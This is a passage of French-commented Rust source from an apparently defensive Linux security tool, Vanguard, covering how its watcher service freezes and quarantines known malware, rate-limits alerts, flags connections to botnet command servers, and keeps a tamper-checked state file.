fn signaler_copies(mut issue: reponse::Issue, partiel: bool) -> reponse::Issue {
    if partiel {
        let message = match &mut issue {
            reponse::Issue::Arrete(quoi) | reponse::Issue::Refuse(quoi) | reponse::Issue::Gele { raison: quoi, .. } => {
                quoi
            }
        };
        message.push_str(tr!(
            ". Recherche des autres copies incomplète",
            ". Search for other copies incomplete"
        ));
    }
    issue
}

/// La lignée à geler du programme `racine` : lui, ce qu'il a lancé (`veille::lignee_de`), et les autres copies en
/// marche de l'inode lancé `inode` (`copies_dans`). Un enfant qui a lancé un autre programme puis quitté la
/// lignée n'y est pas : ce n'est plus le programme jugé.
fn lignee_a_geler(racine: u32, inode: (u64, u64), partiel: &std::cell::Cell<bool>) -> Vec<reponse::Membre> {
    let mut lignee = veille::lignee_de(racine);
    let (copies, incomplet) = copies_dans(std::path::Path::new("/proc"), inode, crate::socle::uid());
    // Le même relevé peut être demandé à plusieurs passes. Un succès ultérieur ne lève pas la réserve.
    if incomplet {
        partiel.set(true);
    }
    let deja: HashSet<u32> = lignee.iter().map(|m| m.0).collect();
    lignee.extend(copies.into_iter().filter(|m| !deja.contains(&m.0)));
    #[cfg(test)]
    let lignee: Vec<reponse::Membre> = lignee
        .into_iter()
        .filter(|(_, _, c)| {
            c.as_deref()
                .is_some_and(|c| arret_permis_en_essai(&c.to_string_lossy()))
        })
        .collect();
    lignee
}

/// Gèle la lignée du programme certain (et ses autres copies en marche) puis l'arrête et le met en quarantaine : le
/// chemin du rançongiciel (`reponse::geler_et_arreter`, sous les garde-fous du blocage, preuve relevée avant). Ce qui
/// est gelé est ce qui a été haché : le même inode lancé, relu juste avant, et le même départ (gel par pidfd, départ
/// relu avant l'arrêt). Le programme se reconnaît à son inode, plus à son chemin : renommé, il est arrêté quand même,
/// et son fichier ne va en quarantaine que si le chemin relu désigne encore l'inode lancé.
fn arreter_certain(
    tenu: &crate::socle::processus::Tenu,
    nom: &str,
    chemin: &str,
    c: crate::protection::sources::Certitude,
) -> reponse::Issue {
    #[cfg(test)]
    if !arret_permis_en_essai(chemin) {
        return reponse::Issue::Refuse("essai : hors du dossier des essais, rien n'est gelé".to_string());
    }
    if !toujours_le_meme(tenu) {
        return reponse::Issue::Refuse(
            tr!(
                "le processus ne tourne plus le programme jugé (parti, relancé ou numéro repris) : rien n'est gelé",
                "the process no longer runs the judged program (exited, re-executed or number reused): nothing is frozen"
            )
            .to_string(),
        );
    }
    let Some(inode) = inode_tenu(tenu) else {
        return reponse::Issue::Refuse(
            tr!(
                "l'inode lancé ne se relit pas : rien n'est gelé",
                "the started inode cannot be read again: nothing is frozen"
            )
            .to_string(),
        );
    };
    let cible = reponse::Cible {
        racine: tenu.pid,
        nom: nom.to_string(),
        chemin: Some(PathBuf::from(chemin)),
        fichier: meme_inode(chemin, tenu).then(|| PathBuf::from(chemin)),
        detection: c.raison().to_string(),
        cle: format!("programme:{}:{chemin}", tenu.pid),
        debut: Some(tenu.debut),
        inode: Some(inode),
    };
    let partiel = std::cell::Cell::new(false);
    let issue = reponse::geler_et_arreter(&cible, || lignee_a_geler(tenu.pid, inode, &partiel));
    signaler_copies(issue, partiel.get())
}

/// Ce que dit l'alerte d'un programme certain qui n'est pas arrêté, selon pourquoi.
fn pourquoi_pas_arrete(e: Exception) -> &'static str {
    match e {
        Exception::Systeme => tr!(
            "C'est un programme du système : le veilleur n'en arrête jamais (une alerte seulement). Ouvrez Vanguard pour vérifier ; vanguard depanner traces garde ses traces.",
            "It is a system program: the watcher never stops one (an alert only). Open Vanguard to check; vanguard depanner traces keeps its traces."
        ),
        Exception::Critique => tr!(
            "C'est un processus critique (ou Vanguard) : jamais arrêté tout seul. Ouvrez Vanguard pour vérifier ; vanguard depanner traces garde ses traces.",
            "It is a critical process (or Vanguard): never stopped automatically. Open Vanguard to check; vanguard depanner traces keeps its traces."
        ),
        Exception::Session => tr!(
            "C'est un accès à distance pendant une session, ou il en descend : jamais arrêté tout seul, pour ne couper personne. Si vous ne l'avez pas voulu, coupez Internet et ouvrez Vanguard.",
            "It is remote access during a session, or comes from one: never stopped automatically, so as to cut no one off. If you did not want it, cut the Internet and open Vanguard."
        ),
        Exception::AutreCompte => tr!(
            "Il tourne sous un autre compte : le veilleur, sans droits, ne l'arrête pas. Ouvrez Vanguard pour le bloquer (droits d'administrateur).",
            "It runs under another account: the watcher, without rights, does not stop it. Open Vanguard to block it (administrator rights)."
        ),
        Exception::HorsDuCompte => tr!(
            "Son fichier n'est pas un fichier de votre compte posé dans vos dossiers (installé : paquet, /opt, Flatpak, Steam, AppImage, ou à un autre compte) : le veilleur ne l'arrête pas tout seul, une liste d'empreintes peut se tromper. Ouvrez Vanguard pour vérifier et le bloquer.",
            "Its file is not a file of your account placed in your folders (installed: package, /opt, Flatpak, Steam, AppImage, or another account's): the watcher does not stop it by itself, a fingerprint list can be wrong. Open Vanguard to check and block it."
        ),
        Exception::PasDAccord => tr!(
            "Vous n'avez pas accepté que le veilleur arrête le malware connu : rien n'est arrêté. Ouvrez Vanguard pour le bloquer ; « vanguard veilleur » propose l'arrêt automatique.",
            "You have not accepted that the watcher stops known malware: nothing is stopped. Open Vanguard to block it; “vanguard watcher” offers the automatic stop."
        ),
        Exception::PasPermis => tr!(
            "La protection active n'arrête rien toute seule ici (coupée, en pause, ou Vanguard en administrateur) : ouvrez Vanguard pour le bloquer.",
            "Active protection stops nothing by itself here (off, paused, or Vanguard running as administrator): open Vanguard to block it."
        ),
        Exception::SansChemin => tr!(
            "Son chemin ne se lit pas : rien n'est arrêté à l'aveugle. Ouvrez Vanguard pour le bloquer.",
            "Its path cannot be read: nothing is stopped blindly. Open Vanguard to block it."
        ),
    }
}

/// La clé d'un programme lancé certain, avant le préfixe du veilleur : liée à l'empreinte de l'inode lancé, pour qu'un
/// choix « normal » de son alerte ne taise pas un autre programme certain posé au même chemin (ES-1 : la clé n'avait
/// que le chemin). Le chemin reste en dernier (`blocage::alerte_designe`). Sans empreinte (jamais pour un certain,
/// jugé par elle), la forme d'avant.
/// raccourci : `raison` est un texte traduit (`sources::Certitude::raison`) : un choix « normal » fait en français ne
/// vaut pas en anglais (sens sûr : l'alerte revient). À remplacer par un code fixe quand cette clé changera de nouveau.
fn cle_brute_certain(raison: &str, objet: &str, empreinte: Option<&[u8; 32]>) -> String {
    match empreinte {
        Some(e) => format!("{raison}|sha256:{}|{objet}", crate::protection::empreintes::hex(e)),
        None => format!("{raison}|{objet}"),
    }
}

/// Un programme lancé certain : arrêté si tout le permet (`decider`), sinon une alerte qui dit pourquoi pas. Un arrêt
/// est toujours notifié ; le reste passe par le débit et « Ce que Vanguard a appris » comme les autres alertes.
fn repondre_certain(
    l: &Lance,
    c: crate::protection::sources::Certitude,
    empreinte: Option<&[u8; 32]>,
    etat: &mut Etat,
    debit: &mut Debit,
) {
    let Lecture::Complet(p) = &l.lecture else { return };
    let Some(tenu) = &l.tenu else { return };
    let raison = c.raison();
    let objet = p.chemin.as_deref().unwrap_or(&p.nom);
    let cle_brute = cle_brute_certain(raison, objet, empreinte);
    let cle = crate::protection::normales::cle_veilleur(&cle_brute);
    // Déclaré normal par la personne : l'alerte d'un programme non arrêté se tait, mais un certain est arrêté quand
    // même (comme le blocage, « sauf une menace certaine ») et l'arrêt est dit : une alerte déclarée normale ne doit
    // pas laisser tourner un logiciel malveillant connu.
    let normale = crate::protection::normales::est_normale(&cle);
    let nom_aff = crate::machine::chasse::nom_montre(objet);
    let decision = match p.chemin.as_deref() {
        Some(chemin) => decider(faits_de(l.pid, &p.nom, chemin, tenu)),
        None => Err(Exception::SansChemin),
    };
    let mut titre = tr!(
        "Vanguard : logiciel malveillant connu lancé",
        "Vanguard: known malware started"
    );
    let mut arrete = false;
    let texte = match decision.and_then(|()| p.chemin.as_deref().ok_or(Exception::SansChemin)) {
        Ok(chemin) => match arreter_certain(tenu, &p.nom, chemin, c) {
            reponse::Issue::Arrete(quoi) => {
                etat.connus_arretes = etat.connus_arretes.saturating_add(1);
                arrete = true;
                titre = tr!(
                    "Vanguard : logiciel malveillant connu arrêté",
                    "Vanguard: known malware stopped"
                );
                trf!(
                    "« {nom_aff} » (PID {}) : {raison}. Le veilleur a gelé ce programme, relevé la preuve, puis l'a arrêté ({}). Seules les copies repérées et autorisées peuvent être arrêtées. La quarantaine s'annule dans « Ce que Vanguard a changé ».",
                    "“{nom_aff}” (PID {}): {raison}. The watcher froze this program, recorded the evidence, then stopped it ({}). Only identified and eligible copies can be stopped. The quarantine can be undone in “What Vanguard changed”.",
                    l.pid,
                    crate::ui::affichable(&quoi)
                )
            }
            reponse::Issue::Gele { raison: refus, geles } => {
                // Seul un vrai garde-fou du blocage mène ici (programme du système, critique, session à distance) :
                // un chemin refusé ou changé est rejoué par l'inode dans `reponse`. Ce garde-fou dit que ce
                // programme ne se touche pas : il est repris tout de suite plutôt que laissé gelé.
                reponse::reprendre(&geles);
                trf!(
                    "« {nom_aff} » (PID {}) : {raison}. Gelé puis repris, pas arrêté : {}. Ouvrez Vanguard pour le bloquer.",
                    "“{nom_aff}” (PID {}): {raison}. Frozen then resumed, not stopped: {}. Open Vanguard to block it.",
                    l.pid,
                    crate::ui::affichable(&refus)
                )
            }
            reponse::Issue::Refuse(refus) => trf!(
                "« {nom_aff} » (PID {}) : {raison}. Rien n'est arrêté : {}. Ouvrez Vanguard pour le bloquer.",
                "“{nom_aff}” (PID {}): {raison}. Nothing is stopped: {}. Open Vanguard to block it.",
                l.pid,
                crate::ui::affichable(&refus)
            ),
        },
        Err(e) => trf!(
            "« {nom_aff} » (PID {}) : {raison}. {}",
            "“{nom_aff}” (PID {}): {raison}. {}",
            l.pid,
            pourquoi_pas_arrete(e)
        ),
    };
    let Some(cle_debit) = cle_d_issue(&cle_brute, normale, arrete) else {
        return;
    };
    let cle = if arrete {
        crate::protection::normales::cle_veilleur(&cle_debit)
    } else {
        cle
    };
    match debit.decider(&cle_debit, true, maintenant()) {
        // Non arrêté : la notification dit comment choisir quoi faire (`vanguard alerte <id>`).
        Decision::Noter { notifier: true } if !arrete => {
            crate::reseau::surveillance::alerter_cle_a_choisir(Genre::Veilleur, &cle, titre, &texte);
        }
        Decision::Noter { notifier: true } => {
            crate::reseau::surveillance::alerter_cle(Genre::Veilleur, &cle, titre, &texte);
        }
        Decision::Noter { notifier: false } => {
            tableau::noter_alerte_cle(Genre::Veilleur, Some(&cle), titre, &texte);
        }
        Decision::Repete => {}
        Decision::Taire => etat.tus = etat.tus.saturating_add(1),
    }
}

/// La clé sous laquelle dire l'issue d'un certain (débit et normales), ou `None` : ne rien dire. L'arrêt a sa propre
/// clé (« arret|… ») : il passe par le même débit que les alertes (une boucle « copie marquée, puis lancée » ferait
/// sinon une notification de bureau par copie ; ce qui est tu est compté et dit dans le résumé), et l'alerte
/// « lancé » déclarée normale ne le tait pas. Un certain non arrêté dont l'alerte est déclarée normale se tait.
fn cle_d_issue(cle_brute: &str, normale: bool, arrete: bool) -> Option<String> {
    if arrete {
        Some(format!("arret|{cle_brute}"))
    } else if normale {
        None
    } else {
        Some(cle_brute.to_string())
    }
}

/// Une connexion fermée, jugée par les serveurs de commande connus : seulement vers Internet.
fn juger_prise(f: &FinPrise, serveurs: &ServeursDeCommande) -> Option<Alerte> {
    let ip = f.distante.ip().to_canonical();
    if !crate::socle::adresses::sur_internet(ip) {
        return None;
    }
    let serveur = serveurs.serveur(ip, f.distante.port())?;
    let protocole = match f.protocole {
        Some(17) => "UDP",
        Some(6) => "TCP",
        _ => "TCP/UDP",
    };
    Some(Alerte {
        cle: SocketAddr::new(ip, f.distante.port()).to_string(),
        grave: true,
        genre: Genre::Botnet,
        titre: tr!(
            "Vanguard : connexion fermée avec un serveur de botnet",
            "Vanguard: closed connection with a botnet server"
        )
        .to_string(),
        texte: trf!(
            "{serveur} : connexion {protocole} avec un serveur de commande connu, fermée. Le programme n'est plus connu : le noyau ne le donne pas à la fin d'une connexion. Ouvrez « Après une infection » : coupez Internet d'abord.",
            "{serveur}: {protocole} connection with a known command server, closed. The program is no longer known: the kernel does not give it at the end of a connection. Open “After an infection”: cut the Internet first."
        ),
    })
}

// ───────────────────────────── Débit, pur ─────────────────────────────

/// Une même alerte n'est redite qu'après 6 heures.
const REDIRE_APRES: i64 = 6 * 3600;
const DEJA_MAX: usize = 1024;
/// Au journal, au plus 10 alertes par heure et 20 par jour : il en garde 500 en tout (`tableau`), et celles de la
/// surveillance ne doivent pas en être chassées.
const JOURNAL_PAR_HEURE: usize = 10;
const JOURNAL_PAR_JOUR: usize = 20;
/// Au plus 3 notifications par tranche de 10 minutes, et seulement pour le grave.
const NOTIFICATIONS: usize = 3;
const TRANCHE_NOTIFICATIONS: i64 = 600;

#[derive(Debug, PartialEq, Eq)]
enum Decision {
    Noter {
        notifier: bool,
    },
    /// Déjà notée il y a moins de 6 heures.
    Repete,
    /// Au-delà du débit : comptée, puis dite dans le résumé.
    Taire,
}

#[derive(Debug, Default)]
struct Debit {
    deja: HashMap<String, i64>,
    journal: VecDeque<i64>,
    notifications: VecDeque<i64>,
    tues: u32,
    dernier_resume: Option<i64>,
}

impl Debit {
    fn decider(&mut self, cle: &str, grave: bool, maintenant: i64) -> Decision {
        if self.repete(cle, maintenant) {
            return Decision::Repete;
        }
        self.journal.retain(|&q| maintenant.saturating_sub(q) < 24 * 3600);
        let derniere_heure = self
            .journal
            .iter()
            .filter(|&&q| maintenant.saturating_sub(q) < 3600)
            .count();
        if derniere_heure >= JOURNAL_PAR_HEURE || self.journal.len() >= JOURNAL_PAR_JOUR {
            self.tues = self.tues.saturating_add(1);
            return Decision::Taire;
        }
        // Une alerte tue n'a livré que son compte au résumé. Elle reste admissible dès la
        // prochaine place au journal et ne chasse pas une alerte réellement notée.
        self.retenir(cle, maintenant);
        self.journal.push_back(maintenant);
        self.notifications
            .retain(|&q| maintenant.saturating_sub(q) < TRANCHE_NOTIFICATIONS);
        let notifier = grave && self.notifications.len() < NOTIFICATIONS;
        if notifier {
            self.notifications.push_back(maintenant);
        }
        Decision::Noter { notifier }
    }

    /// Une alerte de rançongiciel grave : seulement pas redite pour la même clé dans les 6 heures (`repete`), jamais tue
    /// par le plafond du journal ni par celui des notifications, qu'un programme du compte remplirait d'abord.
    fn decider_rancon(&mut self, cle: &str, maintenant: i64) -> Decision {
        if self.repete(cle, maintenant) {
            return Decision::Repete;
        }
        self.retenir(cle, maintenant);
        Decision::Noter { notifier: true }
    }

    /// La clé a-t-elle été dite il y a moins de 6 heures ?
    fn repete(&self, cle: &str, maintenant: i64) -> bool {
        self.deja
            .get(cle)
            .is_some_and(|&quand| maintenant.saturating_sub(quand) < REDIRE_APRES && quand <= maintenant)
    }

    /// La clé vient d'être dite (au plus `DEJA_MAX` retenues, la plus vieille chassée) : jamais pour une alerte tue.
    fn retenir(&mut self, cle: &str, maintenant: i64) {
        if self.deja.len() >= DEJA_MAX && !self.deja.contains_key(cle) {
            self.deja
                .retain(|_, &mut quand| maintenant.saturating_sub(quand) < REDIRE_APRES);
            if self.deja.len() >= DEJA_MAX
                && let Some(plus_vieille) = self.deja.iter().min_by_key(|(_, q)| **q).map(|(c, _)| c.clone())
            {
                self.deja.remove(&plus_vieille);
            }
        }
        self.deja.insert(cle.to_string(), maintenant);
    }

    /// Le nombre d'alertes tues à dire maintenant, au plus une fois par heure.
    fn resume(&mut self, maintenant: i64) -> Option<u32> {
        if self.tues == 0 || self.dernier_resume.is_some_and(|d| maintenant.saturating_sub(d) < 3600) {
            return None;
        }
        self.dernier_resume = Some(maintenant);
        Some(std::mem::take(&mut self.tues))
    }
}

/// Ce que le temps réel n'a pas pu vérifier, compté d'heure en heure : file pleine, débordement ou fichier trop gros
/// ne laissent sinon qu'un compteur dans l'état, que personne ne lit. Une hausse au bout de l'heure devient une
/// alerte du journal, au débit du veilleur.
#[derive(Debug, Default)]
struct NonVerifiesParHeure {
    /// Le début de l'heure en cours et le compte d'alors ; `None` : pas encore de relevé.
    depart: Option<(i64, u64)>,
}

impl NonVerifiesParHeure {
    /// Le nombre de fichiers non vérifiés pendant l'heure qui vient de finir, s'il y en a. Un compte qui baisse
    /// (temps réel redémarré, compteurs remis à zéro) repart de lui.
    fn tour(&mut self, r: &fichiers::Releve, maintenant: i64) -> Option<u64> {
        let n = r.a_signaler();
        let Some((debut, base)) = self.depart else {
            self.depart = Some((maintenant, n));
            return None;
        };
        if n < base {
            self.depart = Some((debut, n));
            return None;
        }
        if maintenant.saturating_sub(debut) < 3600 {
            return None;
        }
        self.depart = Some((maintenant, n));
        Some(n.saturating_sub(base)).filter(|&d| d > 0)
    }
}

/// Note l'alerte horaire des fichiers non vérifiés, au débit du veilleur (journal, sans notification).
fn alerter_non_verifies(n: u64, debit: &mut Debit, etat: &mut Etat) {
    let cle = format!("fichiers-non-verifies|{}", maintenant().div_euclid(3600));
    let titre = tr!(
        "Vanguard : temps réel, fichiers non vérifiés",
        "Vanguard: real-time scanning, files not verified"
    );
    let texte = trf!(
        "Temps réel : {n} fichier(s) non vérifié(s) depuis 1 h (file pleine, trop gros, illisibles ou débordement du noyau) : jamais comptés sains ; la passe horaire reprend ceux de la semaine, « vanguard antivirus » analyse les endroits à risque en entier.",
        "Real-time scanning: {n} file(s) not verified in the last hour (queue full, too large, unreadable or kernel overflow): never counted as clean; the hourly pass picks up this week's, “vanguard antivirus” scans the risky places in full."
    );
    match debit.decider(&cle, false, maintenant()) {
        Decision::Noter { .. } => tableau::noter_alerte(Genre::Veilleur, titre, &texte),
        Decision::Repete => {}
        Decision::Taire => etat.tus = etat.tus.saturating_add(1),
    }
}

// ───────────────────────────── État, sur le disque ─────────────────────────────

/// Ce que le service écrit toutes les minutes, et que le bilan et le menu relisent. Aucune ligne de commande n'y va.
#[derive(Debug, Default, Clone, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub(crate) struct Etat {
    pub pid: u32,
    /// Secondes depuis 1970, comme `battement`.
    pub depuis: i64,
    pub battement: i64,
    pub lancements: u64,
    pub lus: u64,
    /// Parmi les lus en entier, ceux d'un autre compte : la ligne de commande seule, leur programme ne se lisant pas
    /// sans droits (le dossier d'où ils partent n'est donc pas jugé).
    pub sans_programme: u64,
    pub noms_seuls: u64,
    pub partis: u64,
    pub non_lus: u64,
    /// Demandes d’empreinte sans résultat. Plusieurs peuvent concerner le même programme.
    pub non_haches: u64,
    pub prises: u64,
    pub perdus: u64,
    pub tus: u64,
    pub tampon: usize,
    /// Les listes de serveurs de commande qui n'ont pas pu servir ; `None` : toutes vérifiées.
    pub listes: Option<String>,
    /// Pourquoi les fins de prises ne s'écoutent pas ; `None` : elles s'écoutent.
    pub sans_prises: Option<String>,
    /// /proc ne montre que les programmes du compte (hidepid) : ceux des autres passent pour partis.
    pub masque: bool,
    pub en_pause: bool,
    pub raison_arret: Option<String>,
    /// Les derniers partis avant lecture : (PID, parent s'il était connu).
    pub derniers_partis: Vec<(u32, Option<u32>)>,
    // ── Veille anti-rançongiciel (dossiers personnels) ──
    /// La surveillance des fichiers est allumée (accord donné) et en marche.
    pub rancon_actif: bool,
    /// Changements de fichiers vus en direct.
    pub rancon_changements: u64,
    /// Rafales jugées Grave ou plus.
    pub rancon_rafales: u64,
    /// Rançongiciels gelés (quasi certains).
    pub rancon_gels: u64,
    /// Programmes certains (malware connu, marque d'essai) arrêtés au lancement, avec l'accord de la personne.
    pub connus_arretes: u64,
    /// Débordements de la file de surveillance des fichiers.
    pub rancon_perdus: u64,
    /// Les PID restés gelés par le veilleur (un tiers peut les reprendre : la surveillance horaire le dit).
    pub pids_geles: Vec<u32>,
    /// Pourquoi la veille voulue est inactive ou seulement partielle (inscription refusée, erreur de lecture).
    pub rancon_sans: Option<String>,
    /// La dernière lignée jugée normale et reprise, le temps de la fenêtre (`LigneeTue`) : en mémoire seulement.
    #[serde(skip)]
    pub lignee_tue: Option<LigneeTue>,
    // ── Temps réel des fichiers (fanotify, dossiers où arrivent les menaces) ──
    pub fichiers: fichiers::Releve,
    /// Jusqu'où le temps réel des fichiers était à jour (secondes depuis 1970) : au redémarrage, les dossiers sont
    /// relus depuis ce moment, et ce qui y est arrivé pendant l'arrêt est examiné. 0 : jamais noté.
    pub fichiers_a_jour: i64,
}

const DERNIERS_PARTIS: usize = 10;

/// Le choix de la personne, noté à l'allumage : si l'unité disparaît sans qu'elle l'ait coupée, le bilan le dit.
fn fichier_voulu() -> PathBuf {
    crate::socle::dossier_local().join(VOULU)
}

/// Le veilleur est-il voulu ? La marque, ou l'état scellé des défenses voulues (`voulues`) : la marque effacée seule
/// ne le fait pas oublier.
pub(crate) fn voulu() -> bool {
    fichier_voulu().is_file() || matches!(voulues::souvenir(Defense::Veilleur), voulues::Souvenir::Voulue(_))
}

/// L'arrêt du malware connu au lancement est-il voulu ? L'état scellé seul (`voulues`), comme la veille des fichiers :
/// un accord à part de celui du veilleur (qui observait seulement quand il a été donné), demandé par le geste.
pub(crate) fn arret_voulu() -> bool {
    matches!(voulues::souvenir(Defense::ArretVeilleur), voulues::Souvenir::Voulue(_))
}

fn marquer(fichier: &std::path::Path) {
    if let Some(d) = fichier.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    let _ = std::fs::write(fichier, b"");
}

/// Le fichier qui note le choix de surveiller les dossiers contre les rançongiciels.
fn fichier_rancon_voulu() -> PathBuf {
    crate::socle::dossier_local().join(RANCON_VOULU)
}

/// La veille anti-rançongiciel est-elle voulue ? L'état scellé seul (`voulues`) : effacer la marque ne la coupe pas,
/// et la poser ne l'allume pas (elle peut geler un programme : c'est un accord à part, donné par le geste). La marque
/// d'une version d'avant est reprise une fois, à la mise à jour (`adopter_les_marques`). Un état qui ne peut pas
/// être cru ne l'allume pas, mais le bilan le dit.
pub(crate) fn rancon_voulu() -> bool {
    matches!(voulues::souvenir(Defense::Rancongiciel), voulues::Souvenir::Voulue(_))
}

/// Parmi `pids`, ceux qui sont encore gelés (état « T ») : un PID mort ou repris par un autre processus ne l'est
/// plus, et ne doit ni être dit gelé ni recevoir de SIGCONT.
fn encore_geles(pids: Vec<u32>) -> Vec<u32> {
    pids.into_iter()
        .filter(|&p| crate::socle::processus::est_gele(p) == Some(true))
        .collect()
}

/// L'état écrit par le service, s'il est tel qu'il l'a écrit (scellé, `sceau`), et sinon pourquoi il ne peut pas
/// être cru. Forgé, il faisait passer un faux veilleur pour vivant, compteurs à zéro, et ses `pids_geles` recevaient
/// SIGCONT : il n'est alors ni cru ni rejoué.
fn lire_etat_dans(dossier: &std::path::Path) -> (Option<Etat>, Option<String>) {
    lire_etat_par(dossier, true)
}

/// L'état du veilleur en un nom fermé (`actif`, `arrete`, `coupe`, `non-verifie`), lu sans rien écrire (ni sceau
/// rattrapé ni adopté) : pour la porte de lecture des assistants d'IA (`porte_mcp`).
pub(crate) fn etat_court_sans_ecrire() -> &'static str {
    let activee = crate::machine::linux::natif::unite_activee(UNITE, true);
    let (etat, doute) = lire_etat_par(&crate::socle::dossier_local(), false);
    if doute.is_some() {
        return "non-verifie";
    }
    let vivant = etat.is_some_and(|e| vivant_d_apres(&e, maintenant()));
    match (activee, vivant) {
        (Some(true), true) => "actif",
        (Some(true), false) => "arrete",
        (None, _) => "non-verifie",
        (Some(false), _) => "coupe",
    }
}

/// `juger` : par `sceau::lire_dans` (qui peut rattraper et réécrire les sceaux) ; sinon par `sceau::lire_sans_ecrire`.
/// Les deux appels restent écrits en clair : l'inventaire vérifie que chaque nom scellé passe par une fonction de
/// `sceau`.
fn lire_etat_par(dossier: &std::path::Path, juger: bool) -> (Option<Etat>, Option<String>) {
    use crate::sceau::Lecture as L;
    let lu = if juger {
        crate::sceau::lire_dans(dossier, ETAT)
    } else {
        crate::sceau::lire_sans_ecrire(dossier, ETAT)
    };
    let octets = match lu {
        L::Absent | L::Inconnu => return (None, None),
        L::Intact(o) => o,
        // Accepté tel quel à la mise à jour d'une version qui l'écrivait sans sceau : écrit par le veilleur.
        L::Adopte(o) if crate::sceau::repris_dans(dossier, ETAT) => o,
        L::Adopte(_) => {
            return (
                None,
                Some(
                    tr!(
                        "son état a été accepté tel quel après des sceaux refaits",
                        "its state was accepted as it was after seals were remade"
                    )
                    .to_string(),
                ),
            );
        }
        L::Falsifie(_) => {
            return (
                None,
                Some(
                    tr!(
                        "son état a été changé hors de Vanguard",
                        "its state was changed outside Vanguard"
                    )
                    .to_string(),
                ),
            );
        }
        L::Illisible(e) => {
            return (
                None,
                Some(trf!("son état ne se lit pas : {e}", "its state cannot be read: {e}")),
            );
        }
    };
    match serde_json::from_slice(&octets) {
        Ok(e) => (Some(e), None),
        Err(e) => (
            None,
            Some(trf!("son état ne se lit pas : {e}", "its state cannot be read: {e}")),
        ),
    }
}

fn lire_etat() -> Option<Etat> {
    lire_etat_dans(&crate::socle::dossier_local()).0
}

fn ecrire_etat(etat: &Etat) {
    if let Ok(texte) = serde_json::to_string(etat) {
        let _ = crate::sceau::ecrire(ETAT, texte);
    }
}

fn maintenant() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| i64::try_from(d.as_secs()).unwrap_or(i64::MAX))
}

/// Le service tourne-t-il vraiment ? Un battement de moins de 3 minutes, et le processus noté est bien le veilleur
/// (un numéro repris par un autre programme ne compte pas).
fn vivant_d_apres(etat: &Etat, maintenant: i64) -> bool {
    vivant_selon(etat, maintenant, programme_de_l_unite().as_deref())
}

/// `vivant_d_apres`, contre le programme `attendu` de l'unité : la ligne de commande s'imite, l'image lancée non.
fn vivant_selon(etat: &Etat, maintenant: i64, attendu: Option<&std::path::Path>) -> bool {
    frais(etat, maintenant) && en_marche(etat) && lance_le_programme(etat.pid, attendu)
}

fn frais(etat: &Etat, maintenant: i64) -> bool {
    (0..180).contains(&maintenant.saturating_sub(etat.battement))
}

/// Le programme que lance l'unité (ExecStart=), seulement si c'est bien celle de Vanguard.
fn programme_de_l_unite() -> Option<PathBuf> {
    let texte = std::fs::read_to_string(fichier_unite()).ok()?;
    if !notre_unite(&texte) {
        return None;
    }
    crate::reseau::surveillance::programme_d_une_unite(&texte)
}

/// Le processus `pid` lance-t-il le programme `attendu` ? Lu dans `/proc/<pid>/exe`, l'image lancée : un faux veilleur
/// qui imite la ligne de commande et réécrit l'état ne passe pas pour vivant. Un programme remplacé depuis son
/// lancement (« … (deleted) ») ne compte pas non plus : ce n'est plus celui que le bilan juge sur le disque.
fn lance_le_programme(pid: u32, attendu: Option<&std::path::Path>) -> bool {
    let Some(attendu) = attendu.and_then(|a| a.canonicalize().ok()) else {
        return false;
    };
    pid != 0 && std::fs::read_link(format!("/proc/{pid}/exe")).is_ok_and(|e| e == attendu)
}

/// Les marques d'une version d'avant (veilleur, veille anti-rançongiciel) sans rien de noté dans l'état scellé :
/// notées voulues (`voulues::adopter`, jamais par-dessus un arrêt noté ni un état douteux).
fn adopter_les_marques() {
    if fichier_voulu().is_file() {
        voulues::adopter(Defense::Veilleur);
    }
    if fichier_rancon_voulu().is_file() {
        voulues::adopter_d_avant_dans(&crate::socle::dossier_local(), Defense::Rancongiciel);
    }
}

/// L'unité du veilleur lance-t-elle `cible` ? Une mise à jour de ce programme doit alors relancer le service, même si
/// rien n'est encore noté pour lui (posé par une version d'avant).
pub(crate) fn lance_la_copie(cible: &std::path::Path) -> bool {
    programme_de_l_unite().is_some_and(|p| crate::programmes_poses::meme_chemin(&p, cible))
}

/// Le processus noté dans l'état est-il le veilleur d'avant une mise à jour ? Sa ligne de commande est celle du
/// veilleur, et son image est le programme de l'unité, effacé depuis (« … (deleted) ») : remplacé par une mise à jour
/// (Vanguard, gestionnaire de paquets, cargo) pendant qu'il tournait. Lu dans le fichier tel quel : le veilleur d'avant
/// la 0.88 l'écrit sans sceau, et c'est la seule trace de son numéro. Rien n'est cru de ses compteurs.
fn ancien_veilleur(dossier: &std::path::Path, attendu: Option<&std::path::Path>) -> Option<u32> {
    let attendu = attendu?.canonicalize().ok()?;
    let texte = crate::socle::lire_texte_ordinaire(&dossier.join(ETAT), 1 << 20).ok()?;
    let e: Etat = serde_json::from_str(&texte).ok()?;
    let image = std::fs::read_link(format!("/proc/{}/exe", e.pid)).ok()?;
    let avant = image.to_str()?.strip_suffix(" (deleted)")?;
    (en_marche(&e) && std::path::Path::new(avant) == attendu).then_some(e.pid)
}

/// L'état du veilleur ne se lit pas comme scellé parce que le veilleur d'avant une mise à jour l'écrit encore : pas
/// une falsification (`sceau::constat` ne le dit pas changé hors de Vanguard ; le bilan du veilleur dit le remède).
pub(crate) fn etat_ecrit_par_l_ancien() -> bool {
    ancien_veilleur(&crate::socle::dossier_local(), programme_de_l_unite().as_deref()).is_some()
}

/// Relance le service s'il est en marche : après une mise à jour de la copie qu'il lance (`mise_a_jour`), il
/// garderait sinon l'ancienne en mémoire.
pub(crate) fn relancer_si_actif() {
    let _ = super::dbus::actions::utilisateur(super::dbus::actions::Geste::RedemarrerSiActive, UNITE);
}

/// Le processus noté dans l'état est-il encore le veilleur ?
fn en_marche(etat: &Etat) -> bool {
    etat.pid != 0
        && std::fs::read(format!("/proc/{}/cmdline", etat.pid)).is_ok_and(|o| {
            let mots: Vec<&[u8]> = o.split(|&b| b == 0).collect();
            mots.contains(&b"veilleur".as_slice()) && mots.contains(&b"--servir".as_slice())
        })
}

// ───────────────────────────── Le service ─────────────────────────────

/// Le service, au premier plan, lancé par systemd (`vanguard veilleur --servir`). Rend la sortie : 0 à l'arrêt
/// demandé, 1 sur une erreur inattendue ou passagère (systemd le relance), 77 sur un refus que relancer ne changerait
/// pas (`Refus::sortie`).
fn servir() -> i32 {
    // Chaque programme lu est tenu ouvert (`processus::tenir`) jusqu'à son jugement, à la fin du tour : jusqu'à deux
